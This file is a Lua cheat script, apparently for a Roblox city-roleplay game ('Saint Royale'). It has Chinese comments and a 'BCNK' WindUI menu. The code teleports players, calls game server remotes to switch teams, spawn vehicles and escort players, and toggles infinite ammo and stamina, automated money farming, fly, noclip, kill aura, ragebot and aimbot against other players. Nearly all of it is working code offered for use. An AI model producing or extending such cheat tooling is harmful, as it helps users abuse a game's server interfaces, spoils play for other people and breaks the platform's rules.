		task.wait(0.1)
		if MedicalConfig.Heal or MedicalConfig.Escort or MedicalConfig.LoopLow or MedicalConfig.LoopDead then
			local character, _, myRoot = GetCharacter(LocalPlayer)
			if myRoot then
				for _, player in ipairs(Players:GetPlayers()) do
					if player ~= LocalPlayer and player.Character then
						local hum = player.Character:FindFirstChildOfClass("Humanoid")
						local root = player.Character:FindFirstChild("HumanoidRootPart")
						if hum and root then
							local dist = (root.Position - myRoot.Position).Magnitude
							if MedicalConfig.Heal and hum.Health < hum.MaxHealth and dist <= MedicalConfig.HealRadius and character:FindFirstChild("MT First Aid Kit") then
								fireAllPrompts(player.Character)
								fireAllPrompts(character)
							elseif MedicalConfig.Escort and hum.Health > 0 and dist < 15 then
								local pf = getPlayerFunc()
								if pf then
									pcall(function() pf:InvokeServer("escortPlayer", "Arrested", player) end)
								end
							elseif (MedicalConfig.LoopLow or MedicalConfig.LoopDead) and not medicalSkip(player) then
								if (not MedicalConfig.NearOnly) or dist <= MedicalConfig.NearDist then
									if MedicalConfig.LoopLow and hum.Health > 0 and hum.Health < 100 then
										myRoot.CFrame = root.CFrame + Vector3.new(0, 3, 0)
										break
									end
									if MedicalConfig.LoopDead and hum.Health <= 0 then
										myRoot.CFrame = root.CFrame + Vector3.new(0, 3, 0)
										break
									end
								end
							end
						end
					end
				end
			end
		end
	end
end)

-- ============================================================
-- 【地图传送】城市 RP 全地点表（固定 / 售货机 / 银行 / 队伍点 / 加油站 / 维修 / 偷车 / 送货）
-- ============================================================
local LocationTable = {
	["固定｜车辆经销商"] = Vector3.new(3719.9501953125, 3.018573522567749, -333.3118591308594),
	["固定｜圣奥里服装店"] = Vector3.new(3617.91259765625, 3.1072206497192383, -452.8206481933594),
	["固定｜圣奥里码头"] = Vector3.new(4527.65625, -23.968238830566406, -280.59356689453125),
	["固定｜圣奥里餐饮店"] = Vector3.new(3182.416748046875, 3.01859188079834, 426.5179138183594),
	["固定｜宠物店"] = Vector3.new(3678.237305, 3.01792, 693.114624),
	["固定｜圣奥里大码头"] = Vector3.new(2736.307617, 2.630299, -1120.333008),
	["固定｜圣奥里海滩桥下(消星点)"] = Vector3.new(3964.504395, -25.068211, -854.057251),
	["固定｜大景超市"] = Vector3.new(3936.582764, 3.038293, 1136.326416),
	["固定｜大景餐饮店"] = Vector3.new(4476.997559, 3.037825, 906.802979),
	["固定｜大景卖车店"] = Vector3.new(3434.377441, 42.931786, 2687.99707),
	["固定｜莱斯维尔餐饮店"] = Vector3.new(753.757812, 3.039824, 998.132996),
	["固定｜莱斯维尔服装店"] = Vector3.new(820.745117, 2.766988, 1047.445679),
	["固定｜莱斯维尔自由广场"] = Vector3.new(926.523376, 2.630995, 865.764771),
	["固定｜莱斯维尔码头(游艇)"] = Vector3.new(947.84021, -22.529087, 1216.085693),
	["固定｜米尔顿居民区"] = Vector3.new(-528.565552, 2.630996, 1331.981689),
	["固定｜约克镇枪店"] = Vector3.new(-323.869293, 3.037825, 37.14967),
	["固定｜约克镇重生点"] = Vector3.new(-219.560318, 3.039824, -85.725433),
	["固定｜约克镇当铺"] = Vector3.new(-168.513733, 3.039, -106.926529),
	["固定｜约克镇卫星车"] = Vector3.new(-302.093567, 3.037825, -167.621017),
	["固定｜约克镇中心点"] = Vector3.new(-275.995209, 2.630996, -139.985352),
	["固定｜黑市"] = Vector3.new(1038.969849, -22.73295, 895.430237),
	["固定｜渔夫码头"] = Vector3.new(-50.147552, -24.555279, 1462.145996),
	["固定｜农场"] = Vector3.new(-1268.339233, 2.572412, 2560.060303),
	["固定｜监狱门口"] = Vector3.new(-1697.931885, 2.630666, 1284.567383),
	["固定｜监狱广场"] = Vector3.new(-1600.602417, 2.631028, 1268.060059),
	["固定｜代尔山"] = Vector3.new(847.062988, 194.115753, -326.212708),
	["固定｜瀑布洞穴(消星点)"] = Vector3.new(3040.956055, 109.688538, 2711.069336),
	["固定｜大桥"] = Vector3.new(949.014954, 25.215754, 2897.654785),
	["固定｜地图右下(消星点)"] = Vector3.new(-1651.38501, 2.414712, 3225.27832),
	["固定｜游戏厅"] = Vector3.new(2934.893799, 2.956458, 1693.660034),
	["固定｜高尔夫"] = Vector3.new(2280.76709, 3.037836, 1982.3573),
	["售货机｜游戏厅售货机"] = Vector3.new(2905.1, -337.11, 1733.39),
	["售货机｜警察局售货机"] = Vector3.new(3372.79, -337.46, -476.88),
	["售货机｜医院售货机"] = Vector3.new(3943.85, -337.12, -201.67),
	["售货机｜当铺售货机"] = Vector3.new(-208.57, -337.05, -97.18),
	["银行｜小银行"] = Vector3.new(-678.77, -337.12, -104.65),
	["银行｜大银行"] = Vector3.new(3134.9, -321.84, -270.04),
	["队伍点｜警察局"] = Vector3.new(3315.72, 3.02, -481.83),
	["队伍点｜医院"] = Vector3.new(3895.47, 3.02, -179.65),
	["队伍点｜火焰"] = Vector3.new(3579.31, 8.41, 579.73),
	["队伍点｜转运"] = Vector3.new(4150.27, 2.63, 942.63),
	["队伍点｜送货"] = Vector3.new(4401.01, 3.04, 1607.59),
	["队伍点｜道路服务"] = Vector3.new(4274.56, 2.63, 1200.6),
	["队伍点｜圣奥里平民重生点"] = Vector3.new(3744.05, 2.63, -403.97),
	["队伍点｜约克镇平民重生点"] = Vector3.new(-250.24, 2.63, -82.67),
	["加油站｜加油站1"] = Vector3.new(4517.21, -24.83, 111.44),
	["加油站｜加油站2"] = Vector3.new(-918.75, 2.63, 1110.16),
	["加油站｜加油站3"] = Vector3.new(2252.2, 2.63, 92.21),
	["加油站｜加油站4"] = Vector3.new(1150.41, 2.63, -841.89),
	["加油站｜加油站5"] = Vector3.new(-1620.28, 2.63, 1795.99),
	["维修｜船艇维修店"] = Vector3.new(4091.92, -17.28, 2861.75),
	["维修｜圣奥里车辆维修"] = Vector3.new(2783.67, 2.63, -413.05),
	["维修｜约克镇车辆维修"] = Vector3.new(-399.23, 2.63, -8.15),
	["偷车｜拆车的地方"] = Vector3.new(3440.26, 43.3, 2680.51),
	["送货｜圣奥里取餐点"] = Vector3.new(3072.51, 3.02, 450.72),
	["送货｜大景取餐点"] = Vector3.new(4537.18, 2.57, 912.38),
	["送货｜莱斯维尔取餐点"] = Vector3.new(755.83, 3.04, 1005.67),
}
local LocationNames = {}
for name in pairs(LocationTable) do table.insert(LocationNames, name) end
table.sort(LocationNames)

local function teleportToPoint(point)
	local _, _, root = GetCharacter(LocalPlayer)
	if not root or not point then return end
	pcall(function() LocalPlayer:RequestStreamAroundAsync(point, 4) end)
	root.CFrame = CFrame.new(point)
	root.AssemblyLinearVelocity = Vector3.zero
	root.AssemblyAngularVelocity = Vector3.zero
end

-- ============================================================
-- 【远程换队】警察 / 医生 / 消防 / 转运 / 配送 / 道路服务；退出当前队伍
-- ============================================================
local TeamList = {
	["警察"]   = { pos = Vector3.new(3376.82, -337.46, -485.25), root = "Gameplay", name = "Police Department" },
	["医生"]   = { pos = Vector3.new(3915.84, -337.12, -140.36), root = "Gameplay", name = "Hospital" },
	["消防"]   = { pos = Vector3.new(3582.2,  -314.66, 609.29),  root = "Gameplay", name = "Fire Department" },
	["转运"]   = { pos = Vector3.new(4163.8,  -337.5,  906.93),  root = "Gameplay", name = "Transit Center" },
	["配送"]   = { pos = Vector3.new(4398.52,  3.04,   1608.58), root = "World",    name = "Delivery Center", nested = "ScriptedPersistent" },
	["道路服务"] = { pos = Vector3.new(4257.18, -337.44, 1189.34), root = "Gameplay", name = "Road Service" },
}

local function findTeamEntrance(entry)
	local container
	if entry.root == "World" then
		container = Workspace:FindFirstChild("World")
		container = container and container:FindFirstChild("Important")
	else
		container = Workspace:FindFirstChild("Gameplay")
	end
	local node = container and container:FindFirstChild(entry.name)
	if node and entry.nested then
		node = node:FindFirstChild(entry.nested)
	end
	return node
end

local function switchTeam(teamName)
	local entry = TeamList[teamName]
	if not entry then return end
	local _, _, root = GetCharacter(LocalPlayer)
	if not root then return end
	local savedCF = root.CFrame
	root.CFrame = CFrame.new(entry.pos)
	task.wait(0.2)
	pcall(function()
		local entrance
		for _ = 1, 20 do
			entrance = findTeamEntrance(entry)
			if entrance and entrance:FindFirstChild("_TeamChangeWithEntrance") then break end
			task.wait(0.03)
		end
		if entrance and entrance:FindFirstChild("_TeamChangeWithEntrance") then
			PlayerFunc:InvokeServer("selectTeam", entrance._TeamChangeWithEntrance._Interaction.TeamChange)
		end
	end)
	task.wait(0.9)
	local _, _, backRoot = GetCharacter(LocalPlayer)
	if backRoot then backRoot.CFrame = savedCF end
end

local function leaveTeam()
	pcall(function() PlayerFunc:InvokeServer("selectTeam", "LeaveTeam") end)
end

-- ============================================================
-- 【生成林肯 LS 2002】从车辆模型库请求生成，拉到面前
-- ============================================================
local function spawnLincoln()
	local stuff = ReplicatedStorage:FindFirstChild("Stuff")
	stuff = stuff and stuff:FindFirstChild("Vehicles")
	stuff = stuff and stuff:FindFirstChild("Civilian")
	stuff = stuff and stuff:FindFirstChild("1")
	stuff = stuff and stuff:FindFirstChild("Lincoln LS 2002")

	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("Interactive")
	world = world and world:FindFirstChild("Main Civilian Spawn")
	world = world and world:FindFirstChild("VehicleSpawns")
	local spawnPoint = world and world:GetChildren()[1]

	if not stuff or not spawnPoint then
		Notify("车辆", "没找到车辆模型或出生点，这个服可能改结构了", "car")
		return
	end

	local gameplay = Workspace:FindFirstChild("Gameplay")
	gameplay = gameplay and gameplay:FindFirstChild("Vehicles")
	local existing = {}
	if gameplay then
		for _, v in ipairs(gameplay:GetChildren()) do existing[v] = true end
	end

	local ok = pcall(function() PlayerFunc:InvokeServer("spawnVehicle", stuff, spawnPoint) end)
	if not ok then
		Notify("车辆", "生成车辆请求失败", "car")
		return
	end

	task.spawn(function()
		local deadline = os.clock() + 3
		local newCar
		while os.clock() < deadline do
			gameplay = Workspace:FindFirstChild("Gameplay")
			gameplay = gameplay and gameplay:FindFirstChild("Vehicles")
			if gameplay then
				for _, v in ipairs(gameplay:GetChildren()) do
					if v:IsA("Model") and v.Name == "Lincoln LS 2002" and not existing[v] then
						newCar = v
						break
					end
				end
			end
			if newCar then break end
			task.wait(0.03)
		end
		if not newCar then
			Notify("车辆", "车生成了但没找到，去出生点看看", "car")
			return
		end
		local _, _, myRoot = GetCharacter(LocalPlayer)
		if not myRoot then return end
		local camera = Workspace.CurrentCamera
		local look = camera and Vector3.new(camera.CFrame.LookVector.X, 0, camera.CFrame.LookVector.Z) or Vector3.new(0, 0, -1)
		if look.Magnitude < 0.001 then look = Vector3.new(0, 0, -1) end
		local params = RaycastParams.new()
		params.FilterType = Enum.RaycastFilterType.Exclude
		params.FilterDescendantsInstances = { LocalPlayer.Character, newCar }
		local hit = Workspace:Raycast(myRoot.Position + Vector3.new(0, 6, 0), Vector3.new(0, -80, 0), params)
		local groundY = hit and hit.Position.Y + 3 or myRoot.Position.Y
		local spot = Vector3.new(myRoot.Position.X, groundY, myRoot.Position.Z)
		pcall(function()
			if newCar:IsA("Model") then
				newCar:PivotTo(CFrame.lookAt(spot, spot + look.Unit))
			else
				newCar.CFrame = CFrame.lookAt(spot, spot + look.Unit)
			end
			for _, part in ipairs(newCar:GetDescendants()) do
				if part:IsA("BasePart") then
					part.AssemblyLinearVelocity = Vector3.zero
					part.AssemblyAngularVelocity = Vector3.zero
				end
			end
		end)
		Notify("车辆", "车已经拉到你面前", "car")
	end)
end

-- ============================================================
-- 【修复 MT 急救包】请求修复补给品（需医生身份）
-- ============================================================
local function repairMedkit()
	local ok = pcall(function() PlayerFunc:InvokeServer("repairReplenishItem", "MT First Aid Kit") end)
	Notify("医疗", ok and "修复成功" or "修复失败，确认自己是医生", "medkit")
end


-- ============================================================
--  菜单层（WindUI，内联）
-- ============================================================
--  Saint Royale · WindUI 菜单（接在功能代码之后）
--  库：Footagesus/WindUI  以本仓库 example 的 API 为准
-- ============================================================
local UI = {}



local Window = WindUI:CreateWindow({
	Title = "BCNK",
	Author = "by BCNK",
	Folder = "BCNK",
	Icon = "ghost",
	IconSize = 44,
	NewElements = true,
	HideSearchBar = false,
	Transparent = true,
	Resizable = true,
	MinSize = Vector2.new(540, 340),
	Topbar = {
		Height = 44,
		ButtonsType = "Mac",
	},
	ToggleKey = Enum.KeyCode.RightShift,
	OpenButton = {
		Title = "BCNK",
		CornerRadius = UDim.new(1, 0),
		StrokeThickness = 3,
		Enabled = true,
		Draggable = true,
		OnlyMobile = false,
		Color = ColorSequence.new(Color3.fromHex("#30FF6A"), Color3.fromHex("#e7ff2f")),
	},
})

-- ====== 左上标题改名 + 右键快捷菜单（收起/展开 · 缩放 · 关闭） ======
do
	UI_ELEMENTS = UI_ELEMENTS or {}

	-- 顶栏 / 悬浮球 上 O 开头的英文（Open、Open BCNK…）一律换成 BCNK
	local function renameOpen()
		local ok, core = pcall(function() return Window:GetInstance() end)
		if not ok or typeof(core) ~= "Instance" then return false end
		for _, o in ipairs(core:GetDescendants()) do
			if (o:IsA("TextLabel") or o:IsA("TextButton")) then
				local cur = o.Text
				if typeof(cur) == "string" and #cur > 0 then
					local low = string.lower(cur)
					if string.find(low, "^open") then
						o.Text = "BCNK"
					elseif string.find(low, "windui") then
						o.Text = string.gsub(cur, "[Ww][Ii][Nn][Dd][Uu][Ii]", "BCNK")
					end
				end
			end
		end
		return true
	end
	for _, t in ipairs({0.1, 0.3, 0.6, 1, 1.6, 2.5, 3.5, 5, 7}) do
		task.delay(t, renameOpen)
	end
	-- 顶栏文字若被后续渲染覆盖，持续纠正 20 秒
	task.spawn(function()
		for _ = 1, 40 do
			task.wait(0.5)
			pcall(renameOpen)
		end
	end)

	-- 顶栏按钮：只留 收起(—) / 缩放(□) / 关闭(×)，按此顺序
	pcall(function()
		Window:DisableTopbarButtons({ "Fullscreen" })
		local bar = Window.UIElements and Window.UIElements.Main and Window.UIElements.Main.Main
			and Window.UIElements.Main.Main.Topbar and Window.UIElements.Main.Main.Topbar.Right
		if bar then
			local order = { Minimize = 1, Resize = 2, Close = 3 }
			for _, obj in ipairs(bar:GetChildren()) do
				local n = obj.Name
				if order[n] then obj.LayoutOrder = order[n] end
			end
		end
	end)

	-- 顶栏按钮：只留 收起(—) / 缩放(□) / 关闭(×)，按此顺序
	pcall(function()
		Window:DisableTopbarButtons({ "Fullscreen" })
		local bar = Window.UIElements and Window.UIElements.Main and Window.UIElements.Main.Main
			and Window.UIElements.Main.Main.Topbar and Window.UIElements.Main.Main.Topbar.Right
		if bar then
			local order = { Minimize = 1, Resize = 2, Close = 3 }
			for _, obj in ipairs(bar:GetChildren()) do
				local n = obj.Name
				if order[n] then obj.LayoutOrder = order[n] end
			end
		end
	end)
end

Window:Tag({ Title = "BCNK", Icon = "crown", Color = Color3.fromHex("#1c1c1c") })

local function Notify(title, desc, icon)
	WindUI:Notify({ Title = title, Desc = desc, Icon = icon or "check" })
end
UI.Notify = Notify

-- 颜色名 <-> Color3，供 ESP / 自瞄 / Hitbox 共用
local COLOR_NAMES = { "红色", "黄色", "绿色", "蓝色", "紫色", "白色", "黑色", "青色", "橙色", "粉色", "彩虹色" }
local NAME_TO_HEX = {
	["红色"] = "#FF0000", ["黄色"] = "#FFFF00", ["绿色"] = "#00FF00", ["蓝色"] = "#0096FF",
	["紫色"] = "#9600FF", ["白色"] = "#FFFFFF", ["黑色"] = "#000000", ["青色"] = "#00FFFF",
	["橙色"] = "#FFA500", ["粉色"] = "#FF69B4", ["彩虹色"] = "#FF0000",
}
local function nameToColor(name) return Color3.fromHex(NAME_TO_HEX[name] or "#FF0000") end
local function colorToName(color)
	local r, g, b = math.floor(color.R * 255 + .5), math.floor(color.G * 255 + .5), math.floor(color.B * 255 + .5)
	for _, n in ipairs(COLOR_NAMES) do
		if n ~= "彩虹色" then
			local c = Color3.fromHex(NAME_TO_HEX[n])
			local cr, cg, cb = math.floor(c.R * 255 + .5), math.floor(c.G * 255 + .5), math.floor(c.B * 255 + .5)
			if cr == r and cg == g and cb == b then return n end
		end
	end
	return "红色"
end

local Purple = Color3.fromHex("#7775F2")
local Yellow = Color3.fromHex("#ECA201")
local Green = Color3.fromHex("#10C550")
local Blue = Color3.fromHex("#257AF7")
local Red = Color3.fromHex("#EF4F1D")
local Grey = Color3.fromHex("#83889E")

-- 包装：每次开关都弹一条通知，并兜住回调里的报错
local function onOff(name, fn)
	return function(v)
		local ok, err = pcall(fn, v)
		Notify(name, v and "已开启" or "已关闭", v and "toggle-right" or "toggle-left")
		if not ok then warn("[Saint] " .. name .. ": " .. tostring(err)) end
	end
end

-- State 开关：写表 + 调对应 setter（原脚本这些标志只被轮询，没有现成 setter）
local function stateToggle(key, setter)
	return function(v)
		State[key] = v
		if setter then pcall(setter, v) end
		Notify(key, v and "已开启" or "已关闭", v and "toggle-right" or "toggle-left")
	end
end

-- */  侧栏分组  /* --
local MainSection = Window:Section({ Title = "主功能", Icon = "solar:home-2-bold" })
local CombatSection = Window:Section({ Title = "战斗与自瞄", Icon = "solar:cursor-square-bold" })
local VisualSection = Window:Section({ Title = "视觉", Icon = "solar:eye-bold" })
local OtherSection = Window:Section({ Title = "其他", Icon = "solar:hamburger-menu-bold" })


-- ============================================================
--  主页
-- ============================================================
do
	local Tab = MainSection:Tab({ Title = "主页", Icon = "solar:home-2-bold", IconColor = Grey, IconShape = "Square" })

	Tab:Section({ Title = "角色状态", TextSize = 14 })
	Tab:Toggle({ Title = "无限体力", Flag = "stamina",
		Callback = stateToggle("stamina") })
	Tab:Space()
	Tab:Toggle({ Title = "无限饥饿", Flag = "food",
		Callback = stateToggle("food") })
	Tab:Space()
	Tab:Toggle({ Title = "无限子弹", Flag = "ammo",
		Callback = stateToggle("infiniteAmmo") })
	Tab:Space()
	Tab:Toggle({ Title = "快速射击", Flag = "rapid",
		Callback = onOff("快速射击", function(v)
			State.rapidFire = v
			if v then ModifyWeaponStats() end
		end) })

	Tab:Space()
	Tab:Section({ Title = "防御", TextSize = 14 })
	Tab:Toggle({ Title = "战斗拦截", Flag = "combatBlock",
		Callback = onOff("战斗拦截", setCombatBlock) })
	Tab:Space()
	Tab:Toggle({ Title = "防布娃娃", Flag = "nogrb",
		Callback = stateToggle("noRagdoll") })
	Tab:Space()
	Tab:Toggle({ Title = "防摔伤", Flag = "nofall",
		Callback = stateToggle("noFallDamage") })
	Tab:Space()
	Tab:Toggle({ Title = "防越狱拉回", Flag = "antiprison",
		Callback = onOff("防越狱拉回", setAntiPrisonPull) })
	Tab:Space()
	Tab:Toggle({ Title = "自动黑客", Flag = "autohack",
		Callback = onOff("自动黑客", setAutoHack) })
	Tab:Space()
	Tab:Section({ Title = "隐身", TextSize = 14 })
	Tab:Toggle({ Title = "隐身模式", Flag = "ghost",
		Callback = onOff("隐身模式", setGhostMode) })
end


-- ============================================================
--  刷钱
-- ============================================================
do
	local Tab = MainSection:Tab({ Title = "刷钱", Icon = "solar:card-bold", IconColor = Yellow, IconShape = "Square" })

	Tab:Section({ Title = "自动赚钱", TextSize = 14 })
	Tab:Toggle({ Title = "自动捡钱", Flag = "automoney",
		Callback = stateToggle("autoMoney") })
	Tab:Space()
	Tab:Toggle({ Title = "自动接任务", Flag = "automission",
		Callback = stateToggle("autoMission") })
	Tab:Space()
	Tab:Toggle({ Title = "优先高收益", Flag = "prio",
		Callback = function(v) MoneyConfig.priorityHighReward = v end })
	Tab:Space()
	Tab:Slider({ Title = "接取间隔", Flag = "missionint",
		Step = 1, Value = { Min = 1, Max = 30, Default = MoneyConfig.missionInterval },
		Callback = function(v) MoneyConfig.missionInterval = v end })

	Tab:Space()
	Tab:Section({ Title = "职业刷钱", TextSize = 14 })
	Tab:Toggle({ Title = "农民", Flag = "farmer",
		Callback = stateToggle("farmer") })
	Tab:Space()
	Tab:Toggle({ Title = "出租车", Flag = "taxi",
		Callback = stateToggle("taxi") })
	Tab:Space()
	Tab:Toggle({ Title = "出租车安全模式", Flag = "taxisafe",
		Callback = function(v) MoneyConfig.taxiSafe = v end })
	Tab:Space()
	Tab:Dropdown({ Title = "出租车延迟模式", Flag = "taxidelay",
		Values = { "随机时间", "距离测算" }, Value = MoneyConfig.taxiDelayMode,
		Callback = function(v) MoneyConfig.taxiDelayMode = v end })
	Tab:Space()
	Tab:Toggle({ Title = "公交车", Flag = "bus",
		Callback = stateToggle("bus") })
	Tab:Space()
	Tab:Toggle({ Title = "高尔夫", Flag = "golf",
		Callback = stateToggle("golf") })
end


-- ============================================================
--  移动
-- ============================================================
do
	local Tab = MainSection:Tab({ Title = "移动", Icon = "solar:wind-bold", IconColor = Green, IconShape = "Square" })

	Tab:Section({ Title = "走路 / 跳跃", TextSize = 14 })
	Tab:Toggle({ Title = "走路加速", Flag = "walk",
		Callback = onOff("走路加速", function(v)
			PlayerConfig.walkEnabled = v
			if v then startWalkLoop() else stopWalkLoop() end
		end) })
	Tab:Space()
	Tab:Slider({ Title = "走路速度", Flag = "walkspeed", Step = 5,
		Value = { Min = 16, Max = 500, Default = PlayerConfig.walkSpeed },
		Callback = function(v) PlayerConfig.walkSpeed = v end })
	Tab:Space()
	Tab:Toggle({ Title = "跳跃增强", Flag = "jump",
		Callback = onOff("跳跃增强", function(v)
			PlayerConfig.jumpEnabled = v
			if v then startJumpHandler() else stopJumpHandler() end
		end) })
	Tab:Space()
	Tab:Slider({ Title = "跳跃高度", Flag = "jumppower", Step = 5,
		Value = { Min = 50, Max = 300, Default = PlayerConfig.jumpPower },
		Callback = function(v)
			PlayerConfig.jumpPower = v
			local c, h = GetCharacter(LocalPlayer)
			if h then pcall(function() h.JumpPower = v end) end
		end })
	Tab:Space()
	Tab:Toggle({ Title = "无限跳", Flag = "infjump",
		Callback = onOff("无限跳", function(v) PlayerConfig.infiniteJump = v end) })

	Tab:Space()
	Tab:Section({ Title = "飞行 / 穿墙", TextSize = 14 })
	Tab:Toggle({ Title = "飞行", Flag = "fly",
		Callback = onOff("飞行", function(v)
			PlayerConfig.flyEnabled = v
			if v then startPlayerFly() else stopPlayerFly() end
		end) })
	Tab:Space()
	Tab:Slider({ Title = "飞行速度", Flag = "flyspeed", Step = 5,
		Value = { Min = 10, Max = 300, Default = PlayerConfig.flySpeed },
		Callback = function(v)
			PlayerConfig.flySpeed = v
			if PlayerConfig.flyEnabled then startPlayerFly() end
		end })
	Tab:Space()
	Tab:Dropdown({ Title = "飞行模式", Flag = "flymode",
		Values = { "传送", "物理" }, Value = PlayerConfig.flyMode,
		Callback = function(v)
			PlayerConfig.flyMode = v
			if PlayerConfig.flyEnabled then startPlayerFly() end
		end })
	Tab:Space()
	Tab:Toggle({ Title = "穿墙", Flag = "noclip",
		Callback = onOff("穿墙", function(v)
			if v then startNoclip() else stopNoclip() end
		end) })
	Tab:Space()
	Tab:Button({ Title = "飞车（当前载具）", Icon = "car", Justify = "Center",
		Callback = function()
			if VehicleFly.active then stopVehicleFly() else startVehicleFly() end
			Notify("飞车", VehicleFly.active and "已开启" or "已关闭", "car")
		end })

end


-- ============================================================
--  战斗
-- ============================================================
do
	local Tab = CombatSection:Tab({ Title = "战斗", Icon = "solar:sword-bold", IconColor = Red, IconShape = "Square" })

	Tab:Section({ Title = "杀戮光环", TextSize = 14 })
	Tab:Toggle({ Title = "启用光环", Flag = "aura",
		Callback = onOff("杀戮光环", function(v) CombatConfig.auraEnabled = v end) })
	Tab:Space()
	Tab:Slider({ Title = "范围", Flag = "aurarange", Step = 5,
		Value = { Min = 10, Max = 200, Default = CombatConfig.auraRange },
		Callback = function(v) CombatConfig.auraRange = v end })
	Tab:Space()
	Tab:Slider({ Title = "伤害", Flag = "auradmg", Step = 1,
		Value = { Min = 1, Max = 100, Default = CombatConfig.auraDamage },
		Callback = function(v) CombatConfig.auraDamage = v end })
	Tab:Space()
	Tab:Slider({ Title = "间隔", Flag = "auraint", Step = 0.01,
		Value = { Min = 0.01, Max = 1, Default = CombatConfig.auraInterval },
		Callback = function(v) CombatConfig.auraInterval = v end })
	Tab:Space()
	Tab:Toggle({ Title = "只打警察", Flag = "aurapol",
		Callback = function(v) CombatConfig.auraOnlyPolice = v end })
	Tab:Space()
	Tab:Toggle({ Title = "只打平民", Flag = "auraciv",
		Callback = function(v) CombatConfig.auraOnlyCivilian = v end })
	Tab:Space()
	Tab:Toggle({ Title = "仅战斗中目标", Flag = "auracombat",
		Callback = function(v) CombatConfig.auraCombatCheck = v end })

	Tab:Space()
	Tab:Section({ Title = "Ragebot", TextSize = 14 })
	Tab:Toggle({ Title = "启用 Ragebot", Flag = "rage",
		Callback = onOff("Ragebot", function(v) RageConfig.enabled = v end) })
	Tab:Space()
	Tab:Slider({ Title = "范围", Flag = "ragerange", Step = 10,
		Value = { Min = 50, Max = 500, Default = RageConfig.range },
		Callback = function(v) RageConfig.range = v end })
	Tab:Space()
	Tab:Dropdown({ Title = "命中部位", Flag = "ragepart",
		Values = { "头部", "躯干", "左臂", "右臂", "左腿", "右腿" }, Value = "头部",
		Callback = function(v) RageConfig.bodyPart = RageBodyParts[v] or "Head" end })
	Tab:Space()
	Tab:Toggle({ Title = "墙壁检查", Flag = "ragewall", Callback = function(v) RageConfig.wallCheck = v end })
	Tab:Space()
	Tab:Toggle({ Title = "存活检查", Flag = "ragealive", Callback = function(v) RageConfig.aliveCheck = v end })
	Tab:Space()
	Tab:Toggle({ Title = "仅战斗中", Flag = "ragecombat", Callback = function(v) RageConfig.combatCheck = v end })
	Tab:Space()
	Tab:Toggle({ Title = "锁定警察", Flag = "ragepol", Callback = function(v) RageConfig.policeLock = v end })
	Tab:Space()
	Tab:Toggle({ Title = "锁定平民", Flag = "rageciv", Callback = function(v) RageConfig.civilianLock = v end })
	Tab:Space()
	Tab:Toggle({ Title = "命中射线", Flag = "ragebeam", Callback = function(v) RageConfig.beam = v end })

	Tab:Space()
	Tab:Section({ Title = "自动铐 / 警察", TextSize = 14 })
	Tab:Toggle({ Title = "自动铐", Flag = "autocuff",
		Callback = onOff("自动铐", function(v)
			State.autoCuff = v
			if v then startAutoCuff() end
		end) })
	Tab:Space()
	Tab:Slider({ Title = "铐人范围", Flag = "cuffrange", Step = 10,
		Value = { Min = 30, Max = 500, Default = PoliceConfig.range },
		Callback = function(v) PoliceConfig.range = v end })
	Tab:Space()
	Tab:Toggle({ Title = "仅战斗中目标", Flag = "cuffcombat",
		Callback = function(v) PoliceConfig.combatCheck = v end })
	Tab:Space()
	Tab:Toggle({ Title = "贴背传送", Flag = "cufftp",
		Callback = function(v) PoliceConfig.teleport = v end })

	Tab:Space()
	Tab:Section({ Title = "范围攻击 Reach", TextSize = 14 })
	Tab:Toggle({ Title = "范围攻击 Reach", Flag = "reach",
		Callback = onOff("范围攻击", function(v)
			reachConfig.Reach = v
			if v then State._startReachLoop() end
		end) })
	Tab:Space()
	Tab:Slider({ Title = "Reach 范围", Flag = "reachrange", Step = 1,
		Value = { Min = 5, Max = 50, Default = reachConfig.Range },
		Callback = function(v) reachConfig.Range = v end })
	Tab:Space()
	Tab:Toggle({ Title = "Reach 打 NPC", Flag = "reachnpc",
		Callback = function(v) reachConfig.Targets.NPCs = v end })
	Tab:Space()
	Tab:Toggle({ Title = "Reach 队伍检查", Flag = "reachteam",
		Callback = function(v) reachConfig.TeamCheck = v end })

	Tab:Space()
	Tab:Section({ Title = "爆胎", TextSize = 14 })
	Tab:Slider({ Title = "爆胎范围", Flag = "tirerrange", Step = 10,
		Value = { Min = 10, Max = 2000, Default = TireConfig.radius },
		Callback = function(v) TireConfig.radius = v end })
	Tab:Space()
	Tab:Button({ Title = "爆全场轮胎", Icon = "flame", Justify = "Center",
		Callback = function() local n = blowTires(2000); Notify("爆胎", ("炸掉 %d 个轮胎"):format(n), "flame") end })
	Tab:Space()
	Tab:Button({ Title = "爆附近轮胎", Icon = "target", Justify = "Center",
		Callback = function() local n = blowTires(60); Notify("爆胎", ("附近 %d 个"):format(n), "target") end })
end


-- ============================================================
--  自瞄
-- ============================================================
do
	local Tab = CombatSection:Tab({ Title = "自瞄", Icon = "solar:cross-circle-bold", IconColor = Purple, IconShape = "Square" })

	Tab:Toggle({ Title = "启用自瞄", Flag = "aim",
		Callback = onOff("自瞄", function(v) AimConfig.enabled = v end) })
	Tab:Space()
	Tab:Dropdown({ Title = "目标模式", Flag = "aimmode",
		Values = { "准心最近", "距离最近", "FOV 内最近" }, Value = AimConfig.targetMode,
		Callback = function(v) AimConfig.targetMode = v end })
	Tab:Space()
	Tab:Dropdown({ Title = "命中部位", Flag = "aimpart",
		Values = { "头", "胸", "左手", "右手" }, Value = AimConfig.targetPart,
		Callback = function(v) AimConfig.targetPart = v end })
	Tab:Space()
	Tab:Slider({ Title = "FOV", Flag = "aimfov", Step = 1,
		Value = { Min = 10, Max = 360, Default = AimConfig.fov },
		Callback = function(v) AimConfig.fov = v end })
	Tab:Space()
	Tab:Slider({ Title = "平滑度", Flag = "aimsmooth", Step = 0.1,
		Value = { Min = 1, Max = 20, Default = AimConfig.smoothness },
		Callback = function(v) AimConfig.smoothness = v end })
	Tab:Space()

	Tab:Section({ Title = "过滤", TextSize = 14 })
	Tab:Toggle({ Title = "预判弹道", Flag = "aimpred", Callback = function(v) AimConfig.prediction = v end })
	Tab:Space()
	Tab:Toggle({ Title = "队伍检查", Flag = "aimteam", Callback = function(v) AimConfig.teamCheck = v end })
	Tab:Space()
	Tab:Toggle({ Title = "好友检查", Flag = "aimfriend", Callback = function(v) AimConfig.friendCheck = v end })
	Tab:Space()
	Tab:Toggle({ Title = "墙壁检查", Flag = "aimwall", Callback = function(v) AimConfig.wallCheck = v end })
	Tab:Space()
	Tab:Toggle({ Title = "仅警察", Flag = "aimpol", Callback = function(v) AimConfig.onlyPolice = v end })
	Tab:Space()
